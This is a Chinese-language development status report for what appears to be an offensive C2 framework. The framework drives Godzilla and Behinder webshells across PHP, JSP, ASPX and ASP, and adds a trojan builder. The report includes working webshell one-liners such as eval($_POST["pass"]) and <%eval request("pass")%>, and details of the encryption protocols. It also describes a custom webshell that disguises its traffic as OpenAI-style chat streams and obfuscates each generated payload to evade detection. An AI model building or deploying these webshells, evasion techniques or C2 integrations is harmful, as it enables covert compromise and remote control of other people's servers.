# 适配度盘点 —— 哥斯拉 / 冰蝎 WebShell

> 更新时间：2026-12-12 00:10（**全部 14 个加密器验证完成**）
>
> **结论**：哥斯拉原生的 **14 个加密器全部实现并全部在真马上跑通**；
> **4/4 语言**（PHP、Java、C#、ASP），**7/7 马文件**（`.php` `.jsp` `.jspx` `.aspx` `.ashx` `.asmx` `.asp`）。
> 冰蝎 v3/v4 默认协议另见 §8（php/jsp/jspx/aspx/ashx/asp 六种脚本）。

盘点依据：`godzilla.jar` v4.0.1 反编译源码 + `jar_extract` 模板资源 + 靶机实测，非猜测。
反编译工程（`godzilla/decompiled`、`jar_extract`）留在开发工作区、不随仓库提交；
协议结论见 [`docs/godzilla-protocol.md`](docs/godzilla-protocol.md)。

> 文中靶机地址统一用 RFC 5737 文档地址（`192.0.2.0/24`），口令 / 密钥 / 主机名均为占位符。

---

## 1. 判定口径

一层能通不等于能用，拆成四层：

| 层 | 含义 | 在哪 |
|---|---|---|
| L1 线路层 | 加解密 + 参数序列化，能把报文发对、解开 | `engines/godzilla/codec` |
| L2 会话层 | 能把 payload 投放上去并维持会话 | `engines/godzilla/client` + `engines/godzilla/assets` |
| L3 业务层 | 方法名/参数名映射对得上 | `engines/godzilla/payload` |
| L4 实测 | 在真马上跑通过 | 靶机 |

---

## 2. 哥斯拉原生清单（14 个加密器 / 4 种语言 / 7 种马文件）

| 语言 | 马文件 | 加密器（注册名） |
|---|---|---|
| PHP | `shell.php` | `PHP_XOR_BASE64`、`PHP_XOR_RAW`、`PHP_EVAL_XOR_BASE64` |
| Java | `shell.jsp`、`shell.jspx` | `JAVA_AES_BASE64`、`JAVA_AES_RAW` |
| C# | `shell.aspx`、`shell.ashx`、`shell.asmx` | `CSHAP_AES_BASE64`、`CSHAP_AES_RAW`、`CSHAP_ASMX_AES_BASE64`、`CSHAP_EVAL_AES_BASE64` |
| ASP | `.asp` | `ASP_BASE64`、`ASP_EVAL_BASE64`、`ASP_RAW`、`ASP_XOR_BASE64`、`ASP_XOR_RAW` |

---

## 3. 逐语言适配状态

### PHP —— ✅ 3/3 实测通过

| 项 | 状态 |
|---|---|
| L1 | 3/3 实现（`php_xor.go`） |
| L2 | ✅ 文本 payload（39KB `payload.php`）直推 + session 自愈 |
| L3 | ✅ `execCommand(cmdLine)` / `getFile(dirName)` / `readFileContent(fileName)` / `uploadFile`… |
| L4 | ✅ **三个加密器全部实机验证**（见 §5） |

`PHP_EVAL_XOR_BASE64` 的形态值得记一笔：入口马只有一行 `eval($_POST["pass"])`，
真正的 shell 由客户端**每个请求都带过去**——`pass=<自解码 eval 代码>&<secretKey>=<密文>`，
所以这种马的 `-gen` 产物只有 31 字节。

### Java —— ✅ 2/2 实测通过（本轮新打通）

| 项 | 状态 |
|---|---|
| L1 | 2/2，AES 密文与 JDK 参考实现逐字节一致 |
| L2 | ✅ 推 `payload.classs`（34KB，未改名）+ 请求强制 gzip |
| L3 | ✅ `execCommand` 走 `argsCount`+`arg-N`；下载走 `readFile` |
| L4 | ✅ `.jsp`（BASE64/RAW）与 `.jspx`（BASE64）均跑通 |

打通 Java 需要同时满足三个点，缺一不可：

1. **payload 是二进制类包**：`assets/java_payload.classs`（单文件 class，类名 `payload`，
   内部用 ClassLoader 加载其余类）。直接推原件即可——javassist 改名只影响 `include()`
   加载额外类，基础操作不需要（`JavaShell.dynamicUpdateClassName` 改名失败时本就回落原名）；
2. **请求必须 gzip**：`payload.formatParameter()` 用 `GZIPInputStream` 读参数，
   不压缩会直接抛异常、返回空；
3. **`execCommand` 不认 `cmdLine`**：它只读 `argsCount` + `arg-0..arg-N`，拼成 `String[]`
   丢给 `Runtime.exec()`——所以 **Java 马不支持 `;` `|` 等 shell 元字符**，
   这是哥斯拉本身的限制，不是实现的缺陷。

JSP 马生成不难：`shell.jsp` 只有 27 字节的壳 `<%!{globalCode}%><%{code}%>`，
拼 `base64GlobalCode.bin` + `base64Code.bin` 两个明文模板即可；`.jspx` 再把 `<` `>` 转义。

附带发现（上游 bug，已兜底）：JSP 响应标记用 `new BigInteger(1,md5).toString(16).toUpperCase()`，
**不补前导零**；客户端用补零的 32 位 hex。当 md5 摘要以 `0` 开头（1/16 概率）时两边标记错位。
已实现 `codec.middleAny()`：先按补零找，失败再按「不补零」找，并用 `pass=p13` 的样本实机验证过
（该组合的 md5 是 `02185a…`，正好触发）。

### C# —— ✅ 4/4 实测通过

| 项 | 状态 |
|---|---|
| L1 | 4/4：`CSHAP_AES_BASE64`、`CSHAP_AES_RAW`、`CSHAP_ASMX_AES_BASE64`、`CSHAP_EVAL_AES_BASE64` |
| L2 | ✅ 推 `payload.dll`（20KB 程序集，马端 `Assembly.Load`）+ 请求强制 gzip |
| L3 | ✅ 与 Java 同构（`readFile`、`argsCount`） |
| L4 | ✅ `.aspx`（含 EVAL 的 JScript 页）/ `.ashx` / `.asmx` 在 Win7 + IIS 上全部跑通 |

C# 比 Java 多两个坑：

1. **RAW 变体不能声明 `Content-Type: application/x-www-form-urlencoded`**。
   ASP.NET 见到表单类型会抢先把 body 读去做表单解析，页面里的
   `Context.Request.BinaryRead(ContentLength)` 就拿不到数据（返回 0 字节），
   于是 `defineClass`/`Assembly.Load` 拿到的是**参数**而不是 dll，
   报 `BadImageFormatException: 未能加载文件或程序集"131 bytes loaded from …"`。
   现在由 `codec.ContentTyper` 按加密器决定 Content-Type：BASE64 系给表单，RAW 系不给。
2. **ASMX 是 SOAP**：`CSHAP_ASMX_AES_BASE64` 要把密文塞进
   `<{pass} xmlns="http://tempuri.org/">…</{pass}>` 信封、带 `SOAPAction` 头，且
   **WebMethod 名就是 pass**——所以 ASMX 的 pass 必须是合法 C# 标识符
   （含 `!`、`@` 等特殊字符的口令会编译失败，必须用 `pass123` 这类合法标识符）。这是哥斯拉本身的约束。

3. **EVAL 变体是 JScript 页面**：`<%@ Page Language="Jscript"%><%eval(Request.Item["pass"],"unsafe");%>`，
   脚本随请求带过去（base64 → 套 `eval(...)` → 两层 URL 编码）。本以为 .NET 4 移除了 JScript，
   实测**仍然可用**，一次跑通。标记基于 `md5(secretKey + key16)`（不是 pass），与其他 C# 变体不同。

### ASP —— ✅ 5/5 实测通过

| 项 | 状态 |
|---|---|
| L1 | 5/5：纯 XOR/base64 组合，无 AES |
| L2 | ✅ 文本 payload（16KB `payload.asp`）直推 |
| L3 | ✅ 与 PHP 同构；差异：关闭用 `closeEx`、包含用 `includeCode` |
| L4 | ✅ 五种马在 Win7 + IIS 经典 ASP 上全部跑通 |

ASP 的三点特殊之处：

1. **标记只取 6 位**：`md5(pass+key)[0:6]` 与 `[20:26]`，不是 16 位——因为 ASP 页面会吐大量
   HTML 噪声，短标记更容易定位（同时也更容易撞车，故只在 ASP 用）；
2. **XOR 是 `key[i % len(key)]`（1 基下标）**，16 字节 key 时等价于 PHP 的 `(i+1)&0xF`；
3. **RAW 变体完全明文**：不 base64、不 XOR，靠 `Content-Type: application/octet-stream` +
   `Cookie: <pass>=user` 让马识别请求；`ASP_RAW` 连 XOR 都没有。

`ASP_EVAL_BASE64` 与 PHP/C# 的 EVAL 同构：入口马只有 27 字节 `<%eval request("pass")%>`，
内层 shell 以 **hex 编码**塞进 `evalRequest.bin` 模板（`bd()` 函数逐字节还原后再 Execute），
所以请求体是 `pass=<长 chopper 代码>&<secretKey>=<base64(明文)>`，且内层 shell 的
pass 变成了 secretKey、key 变成 `md5(key16)[0:16]`。

---

## 4. 汇总

| 语言 | L1 线路层 | L2 会话层 | L3 业务层 | 端到端实测 |
|---|---|---|---|---|
| PHP | 3/3 | ✅ | ✅ | ✅ **3/3** |
| Java | 2/2 | ✅ | ✅ | ✅ **2/2** |
| C# | 4/4 | ✅ | ✅ | ✅ **4/4** |
| ASP | 5/5 | ✅ | ✅ | ✅ **5/5** |

**数字**：语言 **4/4**，加密器 **14/14 实现且 14/14 实测**，
马文件 **7/7 可生成并接管**。

---

## 5. 实测记录（靶机 192.0.2.10）

环境 A（`192.0.2.10`）：Ubuntu 26.04 + PHP 8.5.4（`php -S :8888`）+ OpenJDK 21 + Tomcat 9.0.125（`:8090`）。
环境 B（`192.0.2.11`）：Windows 7 + IIS（`dism` 启用 IIS / ASP.NET / **经典 ASP**）+ 站点根 `C://inetpub//wwwroot`。

| 马 | 加密器 | basics | exec | ls | 上传下载 md5 | 会话自愈 |
|---|---|---|---|---|---|---|
| `shell.php` | `PHP_XOR_BASE64` | ✅ | ✅ | ✅ | ✅ 5000B | ✅ 删 session 文件后恢复 |
| `raw.php` | `PHP_XOR_RAW` | — | ✅ | — | — | — |
| `eval.php` | `PHP_EVAL_XOR_BASE64` | — | ✅ | — | — | — |
| `test_shell.jsp` | `JAVA_AES_BASE64` | ✅ | ✅ | ✅ | ✅ 4096B | ✅ 重启 Tomcat 后恢复 |
| `raw_shell.jsp` | `JAVA_AES_RAW` | — | ✅ | — | — | — |
| `x_shell.jspx` | `JAVA_AES_BASE64` | ✅ | ✅ | — | — | — |
| `z_shell.jsp`（pass=p13 触发前导零） | `JAVA_AES_BASE64` | — | ✅ | — | — | — |
| `c_shell.aspx` | `CSHAP_AES_BASE64` | ✅ | ✅ | ✅ | ✅ 3000B | — |
| `c_shell.ashx` | `CSHAP_AES_BASE64` | — | ✅ | — | — | — |
| `c_raw.aspx` | `CSHAP_AES_RAW` | — | ✅ | — | — | — |
| `c_ws.asmx`（pass=pass123） | `CSHAP_ASMX_AES_BASE64` | — | ✅ | — | — | — |
| `c_eval.aspx` | `CSHAP_EVAL_AES_BASE64` | — | ✅ | — | — | — |
| `asp_base64.asp` | `ASP_BASE64` | — | ✅ | — | — | — |
| `asp_xor.asp` | `ASP_XOR_BASE64` | — | ✅ | — | — | — |
| `asp_raw.asp` | `ASP_RAW` | — | ✅ | — | — | — |
| `asp_xor_raw.asp` | `ASP_XOR_RAW` | — | ✅ | — | — | — |
| `asp_eval.asp` | `ASP_EVAL_BASE64` | — | ✅ | — | — | — |

Java 会话自愈的坑：Tomcat 重启后 `HttpSession` 丢失，JSP 会把（gzip 后的）参数当类去
`defineClass`，抛 `ClassFormatError`——这是 `Error` 不是 `Exception`，JSP 里的
`catch(Exception)` 接不住，于是返回 **HTTP 500**。客户端因此把「解不到标记」和「5xx」
都当作会话丢失，重投 payload 再重试（`client.serverBroken`）。

---

## 6. 协议验证结论

14 个加密器全部实测通过（每项都是「客户端 → 真马 → 返回结果」的完整链路）：

```
PHP   PHP_XOR_BASE64 / PHP_XOR_RAW / PHP_EVAL_XOR_BASE64        ✅ 3/3
Java  JAVA_AES_BASE64 / JAVA_AES_RAW（.jsp + .jspx）            ✅ 2/2
C#    CSHAP_AES_BASE64 / CSHAP_AES_RAW / CSHAP_ASMX_AES_BASE64
      / CSHAP_EVAL_AES_BASE64                                   ✅ 4/4
ASP   ASP_BASE64 / ASP_XOR_BASE64 / ASP_RAW / ASP_XOR_RAW
      / ASP_EVAL_BASE64                                         ✅ 5/5
```

协议层没有剩余未知项。**功能层**还有这些没做（不影响「能不能连」，只影响「用得多顺」）：

| 事项 | 说明 |
|---|---|
| ~~`bigFileDownload` / `bigFileUpload`~~ | ✅ **已实现**：>1MB 自动分片（默认 1MB/片，`-chunk` 可调），PHP/Java/C#/ASP 四语言双向验证通过 |
| ~~`execSql`~~ | ✅ **已实现**：`-db` 走 DSN + `-sql`，查询出表格、更新出 `Query OK`，JSON 与 REPL（`!db`/`!sql`）都支持；MySQL 实测通过（含中文与错误分支） |
| ~~Windows 中文编码~~ | ✅ **已实现**：`-e auto` 探测 ACP/OEM 代码页 → 自动 GBK；ASP 固定 UTF-8（payload 自带 CharSet）；顺带修了 exec 参数未走字符集编码的 bug |
| ~~ASP 的 `closeEx` / `includeCode`~~ | ✅ **已实现**：`-close`（PHP `g_close` / Java·C# `close` / ASP `closeEx`）、`-include` + `-run`（代码投放与执行），四语言验证 |

---

## 7. 接 master（监听器节点）—— 2026-12-12

| 项 | 状态 |
|---|---|
| `workercheck -kind listener` | ✅ 合规（L2）：鉴权 / 身份 / `meta_json` / 能力清单 / 19 方法 |
| 必需 10 方法 | ✅ 全实现（含 `SendCommand` 稳定 `task_id`、`GetTaskResults` 排序分页） |
| 可选方法 | ✅ `ListHostsPaged` / `ConsoleExec` / `HostExec` / **`GetBuilderMenu`+`GeneratePayload`**；只有横向四方法如实 `UNIMPLEMENTED` |
| 能力清单 | ✅ 28 ops（19 → 补齐后），`features` = `console_v1` + `host_command_v1` + `builder_v1` |
| 任务目录 `0xA1` / `0xA4` | ✅ 与内置后门同文案同格式（目录缓存 `[[目录项],[文件项]]`，项为 `name*size*perm`） |
| `0xA5` 投递 / `0xA6` 回传 | ✅ **监听器中继**：PHP 3.1MB、ASP 0.6MB（128KB 分片 + 预建文件）、流式 PUSH 2MB，双向 md5 一致 |
| `0xA2` 进程快照 | ✅ Linux `ps -eo` 245 条 / Win7 `wmic` 47 条，v2 JSON 回填 `process_json`，`caps` 加 `proc_list_v2` |
| `0xA7` / `0xB1` / `0xB0` | ✅ 删除（文件/空目录/不存在三态）、建目录（含已存在）、重命名（原生 `moveFile`） |
| `0xA9` / `0xB2` / `0xAA` | ✅ 压缩（POSIX zip / Win7 COM CopyHere）、执行程序（含非零退出码）、杀进程（`kill -9` / `taskkill`） |
| `0x001` / `0x002` | ✅ 语义收敛：退出=置离线并说明且不被翻回在线；睡眠=记录但不生效 |
| Builder | ✅ 五段菜单 + 14 载荷生成；产物经 `push_grants` 落文件节点 trojan 桶，**投到站点根后实测可连可用** |
| master 实机链路 | ✅ 在 192.0.2.10 上注册为 `webshell/v1`，`/c2/cmd`、`/c2/getfilelist`、`/c2/uploadtohost`、`/c2/downfileonhost`、`/c2/getproc`、`/c2/createdir`、`/c2/renamefile`、`/c2/delfileonhost`、`/c2/zipfile`、`/c2/executefile`、`/c2/builder/*` 全通 |
| 主机信息回填 | ✅ 主机名/本地 IP/出口 IP/账户/系统/PID 六项齐全（basics + 命令补探）；冷启动同步补探 |
| 凭据卫生 | ✅ 任务日志 `地址|***|…`，密码/密钥只在 `hosts.json`(0600) |

**明确不对齐的部分**（webshell 语义缺失，如实不声明）：`0xA3` 克隆、`0xA8` 插件、
`0xB3` 终端、`0xB4` 注入、`0xB5` 端口转发、`0xB6-B9` 横向与令牌，以及横向四方法。

设计细节与验收记录见 [MASTER.md](MASTER.md)。

---

## 8. 冰蝎（Behinder）引擎 —— 2026-12-12

冰蝎不是哥斯拉的「另一个加密器」，而是**另一套协议**：它没有固定入口马，
每次请求都现场投一段可执行代码（PHP/ASP 是源码，JSP 是类字节，ASPX 是程序集），
马解密后 eval / defineClass / Assembly.Load。

### 8.1 连接参数（与哥斯拉的本质差别）

| 项 | 哥斯拉 | 冰蝎 |
|---|---|---|
| 口令 | 要 | 要 |
| 密钥 | **独立**，必须给（8-64 位） | **没有**，= `md5(口令)[:16]`（16 字节） |
| 加密器 | 14 选 1 | 无；只有**脚本类型** php/jsp/aspx/asp |
| 会话 | 马内 bootstrap + session | 密钥写在服务端会话里，**必须保持 Cookie** |

监听器 add 指令因此分流（规则由各引擎自己实现 `engines.Connector`）：

```
host-add godzilla <addr> <pass> <key> [codec] [remark]
host-add behinder <addr> <pass> [lang] [remark]      # lang 缺省按 URL 后缀推断
```

### 8.2 四种脚本的适配状态（全部实测通过）

| 脚本 | 加密/封装 | 参数通道 | 载荷 | 实测 |
|---|---|---|---|---|
| php | AES-128-CBC（零 IV）+ base64，请求体带前导 `\n` | 内嵌源码（`assert\|eval(base64_decode(...))`） | 自写 PHP | ✅ 192.0.2.10:8888（PHP 8.5） |
| jsp | AES-128-ECB + base64（单行） | 请求体第二行 + `X-Bh-P` 兜底 | 自写 `U.class`（反射，无 servlet-api 依赖，类版本压到 Java 5） | ✅ 192.0.2.10:8090（Tomcat 9 / JDK 21，用 java9 变体马） |
| aspx | AES-128-CBC（IV=密钥）+ 原始字节 | 程序集尾部 `~~~~~~name:base64,...` | **冰蝎官方** Cmd/BasicInfo/FileOperation/Echo.dll | ✅ Win7 IIS（.aspx） |
| asp | XOR（密钥字节 `(i+1)&15`） | 内嵌源码 | 自写 VBScript | ✅ Win7 IIS 经典 ASP |

功能面（与 bridge 的 `engines.Session` 一一对应）：

| 能力 | php | jsp | aspx | asp |
|---|---|---|---|---|
| 命令执行 | ✅ | ✅ | ✅（官方 Cmd.dll） | ✅（`cmd.exe /c`） |
| 基础信息 | ✅ | ✅ | ✅（官方 BasicInfo.dll） | ✅ |
| 列目录 / 读 / 写 / 删 | ✅ | ✅ | ✅（官方 FileOperation.dll） | ✅ |
| 建目录 / 重命名 | ✅ | ✅ | ✅ | ✅ |
| 分片文件面（0xA5/0xA6） | ✅ 256KB/片 | ✅ 46KB/片 | ✅ 46KB/片（create+append） | ✅ 46KB/片 |

### 8.3 关键坑（都踩过并已修）

1. **PHP 马的入口约定**：明文必须是 `func|code` 两段，源码里的 `|` 会被截断 →
   统一发 `assert|eval(base64_decode('…'));`（与冰蝎官方客户端一致）。
2. **经典 ASP 的 ADODB.Stream**：
   - 写文本会带 UTF-8 BOM → 异或链整体错位 3 字节（解出来全是乱码）；
   - `MidB(byteArray, n)` 会把字节数组**退化成字符串**，MSXML 就没法编 base64 →
     去 BOM 要用 `st.Position = 3` 跳过前 3 字节，不能用 MidB；
   - `SaveToFile` 不能凭空建文件，要先用 FSO 建空文件；
   - MSXML 的 bin.base64 输出带 `77u/` 前缀，要去掉；
   - 元素名必须叫 `base64`（MSXML 的 base64 变换按节点名走）。
3. **ASPX 官方 DLL 的文件句柄**：先建空文件再写会让它报「正由另一进程使用」→
   去掉 PrepareUpload，首块 `create`、后续 `append`（官方 chunked upload 就是这个套路）。
4. **ASPX 的 content 参数是双层 base64**：客户端写的是 `base64(文件块)`，尾标层还会再
   base64 一次。
5. **ASP 的参数是文本通道**：文件块要先 base64 成文本再传，否则字符集转换会毁掉二进制。
6. **ASP 逐字节异或很慢**：整文件读会撞请求超时 → 统一按 46KB 分片读。

### 8.4 与 master 的链路（实测）

- 节点控制台 `bx-host-add …` 加 4 台（php/jsp/aspx/asp），master 主机列表同屏显示，
  `code_type` 为 `behinder:php` 等；
- `/c2/cmd`（`shell …`）在 4 台上全部返回真实输出；
- `0xA5` 投递 300 000 B、`0xA6` 回传 300 000 B，md5 与源一致（`temp` → 主机 → `sync` 桶）。

## 9. xuantong_webshell 引擎（LLM 对话流量伪装）—— 2026-12-12（v2 混淆版）

玄同自己的引擎与后门协议（与哥斯拉无代码/密码学复用），HTTP 层完全改成 **OpenAI 风格流式对话**：
请求是 JSON chat completion（多轮 messages，末条 user content 为密文），响应是
`text/event-stream` 的 `delta.content` 片段；解不开时回普通英文对话。生成期在
`engines/xt/payload/` 做标识符随机化、字符串编码与垃圾代码注入，同一密钥每次产物不同。
详见 [docs/xuantong-webshell.md](docs/xuantong-webshell.md)。

| 层 | 内容 | 状态 |
|---|---|---|
| L1 线路层 | base64 字符表上的 6 位符号流密码（XT keystream）+ `x2` 帧，藏进 JSON content / SSE delta | ✅ 四语言单测 + 实测 |
| L2 会话层 | 无会话状态：每次请求自包含（无 Cookie / session） | ✅ |
| L3 业务层 | op 协议 `ping/info/exec/ls/read/write/size/del/mkdir/mv`，bridge 映射 master 任务 | ✅ |
| L4 实测 | PHP / JSP / ASPX / ASHX / 经典 ASP 五种马部署在靶机 A（Linux）/ 靶机 B（Win7 IIS）并走 master 全链路 | ✅ |

### 9.1 语言与产物

| 语言 | 马文件 | builder 键 | 分片上限 | 实测（2026-12-12） |
|---|---|---|---|---|
| PHP | `chat.php` | `xt_php` | 256 KiB | ✅ 靶机 A（`php -S`） |
| Java JSP | `chat.jsp` | `xt_jsp` | 128 KiB | ✅ 靶机 A（Tomcat 9） |
| Java JSPX | `chat.jspx` | `xt_jsp` + `jspx` | 128 KiB | 生成/单元验证（JSP 同模板） |
| C# ASPX | `chat.aspx` | `xt_aspx` | 128 KiB | ✅ 靶机 B（Win7 IIS） |
| C# ASHX | `chat.ashx` | `xt_aspx` + `ashx` | 128 KiB | ✅ 靶机 B（Win7 IIS） |
| 经典 ASP | `chat.asp` | `xt_asp` | 64 KiB | ✅ 靶机 B（Win7 IIS） |

### 9.2 实测矩阵（master 下发）

- 添加：`xt-host-add <addr> <key16> [lang]` 五种入口全通，`code_type=xuantong_webshell:php|jsp|aspx|asp`；
- 命令 `0xA1`：PHP/JSP（Linux root）与 ASPX/ASHX/ASP（Win7 `iis apppool\defaultapppool`）全通；
- 目录 `0xA4` / 进程 `0xA2`：Linux 与 Win7 均正常（快照刷新含节点新 PID）；
- 文件 `0xA5/0xA6`：496 B 在 PHP、ASPX、ASP 三平台落地并回传成功；
- 原生操作：`0xB1` 建目录（PHP/ASPX）、`0xA9` 压缩（PHP）；
- Builder：REST 生成四种 xt 载荷 7726/10855/11370/12851 B，与 `tools/xtgen` 完全一致；
- 合规：`workercheck` L2。

### 9.3 各语言真坑（写进模板注释）

1. **VBScript 不能索引 COM 返回的字节数组**（VarType 8209）：`b(i)` 报类型不匹配；全链路改用
   「二进制字符串（iso-8859-1 一字节一字符）+ ADODB.Stream」中转，不再索引 byte array。
2. **IIS IUSR 无 Temp 写权限**：经典 ASP 若用「cmd 重定向到临时文件再读」会静默失败
   （`Run` 返回 0 但文件不存在）；改用 `WScript.Shell.Exec` 直接读 StdOut/StdErr。
3. **Win7 站点目标框架较老**：`Environment.Is64BitProcess` 不存在（CS0117），改用 `IntPtr.Size == 8`。
4. **ASHX 结构**：`<% %>` 里的语句块必须包进 `ProcessRequest(System.Web.HttpContext)` 方法。
5. **ASPX 远程 500 无详情**：临时把 `web.config` 的 `customErrors` 关掉才能看到编译错误；
   排查完已删除该临时配置。
